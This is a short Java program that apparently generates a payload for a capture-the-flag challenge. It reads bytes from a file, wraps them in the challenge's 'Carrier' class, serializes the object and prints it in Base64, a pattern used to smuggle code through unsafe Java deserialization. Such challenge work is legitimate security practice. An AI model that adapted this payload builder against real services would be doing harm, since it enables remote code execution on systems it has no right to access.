import java.io.*;
import java.nio.file.*;

public class Gen {
  public static void main(String[] args) throws Exception {
    byte[] code = Files.readAllBytes(Paths.get(args[0]));
    Object obj = new ctf.blueshark.book.Carrier(code);
    ByteArrayOutputStream bos = new ByteArrayOutputStream();
    try (ObjectOutputStream oos = new ObjectOutputStream(bos)) {
      oos.writeObject(obj);
    }
    System.out.println(java.util.Base64.getEncoder().encodeToString(bos.toByteArray()));
  }
}
